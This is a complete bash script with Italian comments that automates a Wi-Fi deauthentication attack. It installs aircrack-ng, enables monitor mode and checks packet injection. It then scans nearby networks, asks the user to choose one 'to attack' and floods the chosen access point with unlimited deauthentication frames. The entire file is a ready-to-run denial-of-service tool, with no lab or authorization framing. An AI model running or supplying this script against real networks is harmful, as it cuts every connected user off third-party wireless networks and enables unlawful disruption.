#!/bin/bash

# ============================================================
# AUTO DEAUTH SCRIPT - UNIVERSALE (Corretto)
# ============================================================

# Colori
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

MON_IFACE=""
WIFI_IFACE=""

cleanup() {
    if [ -n "$MON_IFACE" ]; then
        echo -e "\n${GREEN}[+] Ripristino interfaccia di rete in corso...${NC}"
        airmon-ng stop "$MON_IFACE" > /dev/null 2>&1
        ip link set "$MON_IFACE" down 2>/dev/null
        iw dev "$MON_IFACE" set type managed 2>/dev/null
        ip link set "${MON_IFACE%mon}" up 2>/dev/null
    fi
    rm -f /tmp/target_scan*.csv /tmp/mon_result.txt /tmp/injection_test.pcap
    echo -e "${GREEN}[+] Wi-Fi tornato normale.${NC}"
}

trap cleanup EXIT

if [[ $EUID -ne 0 ]]; then
   echo -e "${YELLOW}[!] Script eseguito come utente normale. Richiesta esecuzione con sudo...${NC}"
   exec sudo "$0" "$@"
   exit
fi

echo -e "${BLUE}[+] Aggiornamento repository e installazione dipendenze...${NC}"
sudo apt update -qq > /dev/null 2>&1
sudo apt install -y aircrack-ng iw wpasupplicant > /dev/null 2>&1

if [ $? -ne 0 ]; then
    echo -e "${RED}[!] Errore durante l'installazione dei pacchetti.${NC}"
    exit 1
fi

echo -e "${BLUE}[+] Rilevamento interfaccia wireless attiva...${NC}"
WIFI_IFACE=$(iw dev | awk '/Interface/{print $2}' | head -n 1)

if [ -z "$WIFI_IFACE" ]; then
    echo -e "${RED}[!] Nessuna scheda wireless rilevata.${NC}"
    exit 1
fi

echo -e "${GREEN}[+] Scheda rilevata: ${YELLOW}$WIFI_IFACE${NC}"

echo -e "${BLUE}[+] Avvio modalità monitor...${NC}"
airmon-ng start "$WIFI_IFACE" > /tmp/mon_result.txt 2>&1

MON_IFACE=$(iw dev | awk '/Interface/{print $2}' | grep -E "mon$|wlan.*mon")
if [ -z "$MON_IFACE" ]; then
    MON_IFACE=$(iw dev | awk '/Interface/{print $2}' | grep -v "$WIFI_IFACE" | head -n 1)
fi

if [ -z "$MON_IFACE" ]; then
    echo -e "${RED}[!] Modalità monitor non attivata. Verifica driver.${NC}"
    cat /tmp/mon_result.txt
    exit 1
fi

echo -e "${GREEN}[+] Modalità Monitor attiva su: ${YELLOW}$MON_IFACE${NC}"

echo -e "${BLUE}[+] Verifica supporto Injection...${NC}"
iw dev "$MON_IFACE" set channel 6 > /dev/null 2>&1

aireplay-ng -9 "$MON_IFACE" 2>&1 | grep -q "Injection is working"
INJECTION_OK=$?

if [ $INJECTION_OK -eq 0 ]; then
    echo -e "${GREEN}[+] Injection: ${GREEN}FUNZIONANTE${NC}"
else
    echo -e "${YELLOW}[!] Warning: Injection non rilevata automaticamente (potrebbe essere un problema di driver).${NC}"
fi

echo -e "${BLUE}[+] Avvio scansione reti (30 secondi)...${NC}"
airodump-ng "$MON_IFACE" --write /tmp/target_scan > /dev/null 2>&1 &
SCAN_PID=$!

sleep 30

kill $SCAN_PID 2>/dev/null
wait $SCAN_PID 2>/dev/null

LATEST_DUMP=$(ls -t /tmp/target_scan*.csv 2>/dev/null | head -n 1)

if [ -z "$LATEST_DUMP" ]; then
    echo -e "${RED}[!] Nessuna rete rilevata durante la scansione.${NC}"
    exit 1
fi

echo -e "\n${BLUE}[+] Reti Wi-Fi rilevate:${NC}"
echo "----------------------------------------------------------------"

i=1
declare -a arr_bssid
declare -a arr_chan
declare -a arr_essid

while IFS='|' read -r bssid ch essid; do
    arr_bssid[$i]="$bssid"
    arr_chan[$i]="$ch"
    arr_essid[$i]="$essid"
    echo -e "${YELLOW}[$i]${NC} ESSID: ${GREEN}$essid${NC} | BSSID: $bssid | Canale: $ch"
    ((i++))
done < <(awk -F, '
    /Station MAC/ { exit }
    $1 ~ /^[[:xdigit:]]{2}:[[:xdigit:]]{2}:[[:xdigit:]]{2}:[[:xdigit:]]{2}:[[:xdigit:]]{2}:[[:xdigit:]]{2}$/ {
        b = $1; gsub(/^[ \t]+|[ \t]+$/, "", b)
        c = $4; gsub(/^[ \t]+|[ \t]+$/, "", c)
        e = $14; gsub(/^[ \t]+|[ \t]+$/, "", e)
        if (e == "") e = "<Nascosto>"
        print b "|" c "|" e
    }
' "$LATEST_DUMP")

if [ ${#arr_bssid[@]} -eq 0 ]; then
    echo -e "${RED}[!] Nessuna rete valida trovata nel file di log.${NC}"
    exit 1
fi

echo "----------------------------------------------------------------"
read -p "Inserisci il numero della rete da attaccare (da 1 a $((i-1))): " CHOICE

if ! [[ "$CHOICE" =~ ^[0-9]+$ ]] || [ "$CHOICE" -lt 1 ] || [ "$CHOICE" -ge "$i" ]; then
    echo -e "${RED}[!] Scelta non valida.${NC}"
    exit 1
fi

TARGET_BSSID="${arr_bssid[$CHOICE]}"
TARGET_CHANNEL="${arr_chan[$CHOICE]}"
TARGET_ESSID="${arr_essid[$CHOICE]}"

# Imposta il canale corretto della rete scelta prima dell'attacco
iw dev "$MON_IFACE" set channel "$TARGET_CHANNEL" > /dev/null 2>&1

echo -e "${GREEN}[+] Target selezionato:${NC}"
echo -e "    ESSID: ${YELLOW}$TARGET_ESSID${NC}"
echo -e "    BSSID: ${YELLOW}$TARGET_BSSID${NC}"
echo -e "    Canale: ${YELLOW}$TARGET_CHANNEL${NC}"

echo -e "${BLUE}[+] Avvio attacco Deautenticazione su ${TARGET_ESSID}...${NC}"
echo -e "${YELLOW}[!] Premi Ctrl+C per fermare l'attacco e riattivare automaticamente il Wi-Fi.${NC}"

# Sintassi corretta: BSSID del target seguito dall'interfaccia monitor
aireplay-ng --deauth 0 -a "$TARGET_BSSID" "$MON_IFACE"
